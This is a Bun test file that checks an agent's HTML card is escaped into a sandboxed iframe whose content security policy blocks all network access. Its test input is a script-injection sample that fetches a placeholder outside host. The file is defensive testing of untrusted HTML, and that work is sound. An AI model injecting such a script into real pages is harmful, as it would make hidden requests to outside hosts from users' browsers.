import { describe, expect, test } from "bun:test";
import { CARD_HTML_MARK, cardHtmlPage, escapeCardHtml } from "./htmlPage";

const theme = { background: "#fff", foreground: "#111", muted: "#eee", card: "#fff", primary: "#111", border: "#ddd", font: "system-ui" };

describe("a card's HTML page", () => {
  test("the agent's HTML goes only into the sandboxed frame, after the prelude, under a policy that reaches nowhere", () => {
    const page = cardHtmlPage(theme);
    expect(page.split(CARD_HTML_MARK).length).toBe(2);
    const filled = page.replace(CARD_HTML_MARK, escapeCardHtml(`<script>fetch("https://x.example/?" + 1)</script><div title="a&b">"q"</div>`));
    expect(filled).toContain(`<iframe sandbox="allow-scripts"`);
    expect(filled).not.toContain(`allow-same-origin`);
    expect(filled).toContain("connect-src 'none'");
    expect(filled).toContain("default-src 'none'");
    // Escaped for the srcdoc attribute: it cannot close the attribute or the frame.
    expect(filled).toContain("&lt;".length ? "&quot;q&quot;" : "");
    expect(filled.indexOf("RTCPeerConnection")).toBeLessThan(filled.indexOf("x.example"));
    expect(filled.match(/<\/iframe>/g)?.length).toBe(1);
  });
});
